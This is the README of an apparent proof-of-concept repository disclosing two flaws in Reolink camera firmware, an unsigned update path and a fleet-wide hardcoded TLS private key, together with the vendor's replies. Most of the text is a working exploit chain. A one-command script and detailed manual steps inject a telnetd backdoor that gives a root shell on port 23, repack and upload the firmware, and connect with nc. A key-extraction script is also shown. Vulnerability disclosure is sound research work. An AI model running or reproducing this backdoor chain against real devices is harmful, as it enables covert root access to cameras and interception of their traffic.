# re0link

## TLDR

Two bugs in Reolink firmware, reported to Reolink in December 2026.

1. **Unsigned firmware update (CWE-347).** The E1 Pro updater checks only the pak magic, a board ID string, and a CRC-32. There is no signature and no secure boot. I rebuilt the stock pak with a 1 KB telnetd, fixed the CRC, and uploaded it through the normal authenticated `Upgrade` API. The camera rebooted with a root shell on port 23. There is also no anti-rollback, so the same path flashes any older build.
2. **Shared TLS key (CWE-321).** Every Reolink firmware image I checked ships the same HTTPS private key and certificate (`self.key` md5 `0206283fd94ad3e524faa22252522433`). The identical pair is in 75 product/hardware/firmware combos across 67 products, builds June 2023 through October 2026.

## 1. Unsigned firmware

Target: Reolink E1 Pro, hardware `IPC_NT1NA45MP`, firmware `v3.1.0.4417_2412122130` (Novatek NA51089, Linux 4.19.91).

The `upgrade` binary validates a pak with: magic `0x32725913`, a board ID match, and a CRC-32. No RSA/ECDSA/SHA check, no secure boot on `app`. Per-section flash rule is "version differs", which also permits downgrades.

The `app` section is a UBI image holding a gzip squashfs. Only ~31 KB of headroom, so the backdoor is `ttd.c`: a 1,040-byte static ARM telnetd (`/mnt/app/ttd`, started from `vg_boot.sh`) that execs `/bin/sh` on port 23.

One command does the whole chain — extract, inject, repack, upload:

```bash
uv run poc/1-unsigned-firmware/root.py <stock.pak> <camera-ip> <admin-password>
sleep 60
nc <camera-ip> 23   # uid=0(root)
```

Needs `mksquashfs`, `unsquashfs`, and `ubinize` (mtd-utils). `root.py` bumps the version to `4419_8888888888` and derives the upload filename from the stock pak name.

The manual steps, if you want them:

```bash
# extract the stock pak and app image
uv run poc/1-unsigned-firmware/pak.py extract stock.pak out/
# modify the app tree: add ttd + "/mnt/app/ttd &" in vg_boot.sh, bump version.json/version_file
mksquashfs app/ app-new.squashfs -comp gzip -b 16384 -all-root -noappend
truncate -s <Filesystem size> app-new.squashfs
printf '[app]\nmode=ubi\nimage=%s/app-new.squashfs\nvol_id=0\nvol_type=dynamic\nvol_name=app\n' "$PWD" > app.ini
ubinize -o app-new.ubi -m 2048 -p 131072 app.ini

uv run poc/1-unsigned-firmware/pak.py build stock.pak app-new.ubi pwn.pak
uv run poc/1-unsigned-firmware/pwn_upload.py <camera-ip> <admin-password> pwn.pak \
  "IPC_NT1NA45MP.4419_8888888888.E1-Pro.5MP.WIFI18.PT.REOLINK.pak"
```

`pwn_upload.py` does `Login` -> `UpgradePrepare` -> chunked `Upgrade` (40960-byte chunks, multipart part `upgrade-package`, filename `<pakname>&<uuid>&<seq>&<total>`). The camera stays fully functional.

## 2. Shared TLS key

Every image ships the same RSA key and self-signed cert (`CN=CERTIFICATE`, generated 2023-05-12). HTTPS is off by default; when enabled nginx serves this key. Anyone with the public firmware can impersonate an affected camera and decrypt RSA-key-exchange sessions.

Same class as CVE-2022-21199 (an older 2016 key). That fix moved the key out of the webroot but kept it hardcoded, and the replacement was itself shared fleet-wide.

Download any firmware image from Reolink's download center and point the script at it:

```bash
uv run poc/2-hardcoded-tls-key/keycheck.py firmware.zip
# 0206283fd94ad3e524faa22252522433  self.key
# 1c894c5bbcdbed405867f50e1f559d36  self.crt
```

## Vendor response

On the unsigned firmware:

> This is a known matter within our team, and we plan to further improve the firmware signature verification mechanism in future updates.
>
> Regarding the severity assessment, we do not agree with the rating proposed in your report. An attacker would first need to obtain administrator privileges, and firmware packages cannot be uploaded remotely. Based on our internal assessment, we classify this matter as a low-severity security issue.

On the shared TLS key:

> The HTTPS functionality on Reolink devices is disabled by default.
>
> When users choose to enable HTTPS, the system explicitly warns them of the potential security risks and recommends that they upload and use their own private certificates.

## Layout

```
poc/1-unsigned-firmware/
  root.py        one command: extract, inject, repack, upload
  pak.py         pak list / extract / rebuild (swap app, fix CRC)
  pwn_upload.py  login + UpgradePrepare + chunked Upgrade
  ttd.c, ttd     1 KB static ARM telnetd
poc/2-hardcoded-tls-key/
  keycheck.py    print the TLS key md5 from a local firmware image
```

Requires `unsquashfs`, `ubireader_extract_file`, `unzip`, and Python 3 with `requests`.
